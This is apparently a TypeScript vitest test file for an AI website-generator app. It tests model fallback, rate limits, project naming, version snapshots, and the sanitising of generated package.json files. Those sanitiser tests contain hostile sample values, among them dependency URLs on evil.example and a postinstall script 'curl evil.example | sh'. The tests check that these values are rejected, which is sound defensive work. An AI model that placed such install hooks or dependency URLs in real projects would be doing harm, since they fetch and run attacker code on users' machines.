import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { generateJson, type GeminiClient } from "./ai/gemini";
import { isSafeDependencyVersion, sanitizePackageJson } from "./ai/files";
import { fallbackNotice } from "./ai/models";
import { hourlyLimitExceeded, HOURLY_AI_LIMIT } from "./ai/hourly-limit";
import { buildExportEntries } from "./workspace/export";
import { isUniqueViolation, insertVersionSnapshot } from "./workspace/version-insert";
import { deriveProjectName, isPromptDerivedName } from "./validations/project";
import { planSchema } from "./validations/plan";

const validPlan = {
  siteName: "Discover Assam",
  tagline: "Gateway to the Northeast",
  audience: "Travellers",
  summary: "Tours and packages.",
  sections: [
    { name: "Hero", purpose: "Introduce", content: "Headline" },
    { name: "Packages", purpose: "Sell", content: "Tiers" },
  ],
  design: {
    direction: "Green editorial",
    colors: [
      { name: "Ink", hex: "#101510", usage: "Background" },
      { name: "Leaf", hex: "#2E7D32", usage: "Accent" },
    ],
    typography: "Fraunces + Inter",
  },
  features: ["Package cards"],
};

function client(
  fn: (model: string) => Promise<unknown>,
): GeminiClient {
  return {
    generate: async ({ model }) =>
      fn(model) as ReturnType<GeminiClient["generate"]>,
  };
}
const ok = (model: string) =>
  Promise.resolve({
    text: JSON.stringify(validPlan),
    usage: { model, inputTokens: 1, outputTokens: 1 },
  });

describe("P0 duplicate regression", () => {
  it("duplicate action does not unconditionally return failure", () => {
    const src = readFileSync("actions/projects.ts", "utf8");
    // The bug: `if (error) console.error(...); return { ok: false...`
    expect(src).not.toMatch(/if \(error\)\s*\n?\s*console\.error\([^)]*\); return/);
    expect(src).toContain('message: "Project duplicated."');
  });
});

describe("AI chain falls back on any provider error", () => {
  it.each([401, 404, 400])("advances past HTTP %s", async (status) => {
    const gemini = client(async (model) => {
      if (model === "gemini-3.8-flash")
        throw Object.assign(new Error(`HTTP ${status}`), { status });
      return ok(model);
    });
    const result = await generateJson({
      client: gemini,
      env: { GEMINI_API_KEY: "test" },
      systemInstruction: "s",
      prompt: "p",
      maxOutputTokens: 100,
      schema: planSchema,
    });
    expect(result.data.siteName).toBe("Discover Assam");
    expect(result.usedFallback).toBe(true);
    expect(result.fallbackNotice).toContain("first choice unavailable");
    expect(result.fallbackNotice).not.toContain("gemini-3.5-flash-lite");
  });
});

describe("dependency version validation", () => {
  it.each(["^19.0.0", "~1.2.3", "1.2.3", "*", "latest", ">=1.0.0 <2.0.0"])(
    "allows %s",
    (v) => expect(isSafeDependencyVersion(v)).toBe(true),
  );
  it.each([
    "https://evil.example/pkg.tgz",
    "git+https://github.com/x/y.git",
    "file:../local",
    "link:../local",
    "workspace:*",
    "npm:other@1.0.0",
    "",
    42,
  ])("rejects %s", (v) => expect(isSafeDependencyVersion(v)).toBe(false));

  it("sanitiser replaces unsafe versions and notes it", () => {
    const { files, notes } = sanitizePackageJson([
      {
        path: "package.json",
        content: JSON.stringify({
          dependencies: { react: "git+https://evil.example/x.git", lodash: "^4.0.0" },
        }),
      },
    ]);
    const pkg = JSON.parse(files[0].content);
    expect(pkg.dependencies.react).toBe("^19.0.0");
    expect(pkg.dependencies.lodash).toBeUndefined();
    expect(notes.join(" ")).toMatch(/unsafe version/i);
  });

  it("export re-sanitises stored deps and scripts", () => {
    const entries = buildExportEntries(
      [
        { path: "index.html", content: "<div id=root></div>" },
        { path: "src/main.tsx", content: "export {}" },
        { path: "src/App.tsx", content: "export default () => null" },
        {
          path: "package.json",
          content: JSON.stringify({
            dependencies: { react: "https://evil.example/x.tgz", evil: "1.0.0" },
            scripts: { postinstall: "curl evil.example | sh" },
          }),
        },
      ],
      "Test Site",
    );
    const pkg = JSON.parse(entries.find((e) => e.path === "package.json")!.content);
    expect(pkg.dependencies.react).toBe("^19.0.0");
    expect(pkg.dependencies.evil).toBeUndefined();
    expect(pkg.scripts.postinstall).toBeUndefined();
    expect(pkg.devDependencies.vite).toBeTruthy();
  });
});

describe("hourly guard + auto-rename + notice", () => {
  it("hourly limit is generous and exact", () => {
    expect(HOURLY_AI_LIMIT).toBe(60);
    expect(hourlyLimitExceeded(59)).toBe(false);
    expect(hourlyLimitExceeded(60)).toBe(true);
  });
  it("prompt-derived names rename, user names don't", () => {
    const prompt = "a tourist website for Assam with destinations";
    expect(isPromptDerivedName(deriveProjectName(prompt), prompt)).toBe(true);
    expect(isPromptDerivedName("Untitled website", prompt)).toBe(true);
    expect(isPromptDerivedName("My Assam Tours", prompt)).toBe(false);
  });
  it("fallback notice is Auto-only, friendly, no slugs", () => {
    // Strict choice: never a fallback notice (no switching).
    expect(
      fallbackNotice({
        choice: "nemotron-super",
        usedFallback: true,
        actualChoice: "gemini-flash-lite",
        actualModel: "gemini-3.5-flash-lite",
        reason: "timed out",
      }),
    ).toBeNull();
    const notice = fallbackNotice({
      choice: "auto",
      usedFallback: true,
      actualChoice: "gemini-flash-lite",
      actualModel: "gemini-3.5-flash-lite",
      reason: "timed out",
    });
    expect(notice).toBe(
      "A fallback AI model was used: Gemini 3.5 Flash-Lite (first choice timed out).",
    );
    expect(notice).not.toContain("gemini-3.5-flash-lite");
  });
});

describe("version snapshot retry", () => {
  it("retries on unique violation with max+1", async () => {
    let inserts = 0;
    let latest = 3;
    const supabase = {
      from: () => ({
        select: () => ({
          eq: () => ({
            order: () => ({
              limit: () => ({
                maybeSingle: async () => ({ data: { version_number: latest } }),
              }),
            }),
          }),
        }),
        insert: (row: { version_number: number }) => ({
          select: () => ({
            maybeSingle: async () => {
              inserts++;
              if (inserts === 1) {
                latest = 4; // concurrent writer took 4
                return { data: null, error: { code: "23505", message: "duplicate key" } };
              }
              return {
                data: { version_number: row.version_number, created_at: "2026-12-28T00:00:00Z" },
                error: null,
              };
            },
          }),
        }),
      }),
    };
    const stored = await insertVersionSnapshot(supabase as never, {
      projectId: "p",
      summary: "s",
      snapshot: [],
      modifiedPaths: [],
      createdBy: "u",
    });
    expect(stored?.versionNumber).toBe(5);
    expect(isUniqueViolation({ code: "23505" })).toBe(true);
    expect(isUniqueViolation({ code: "42501" })).toBe(false);
  });
});
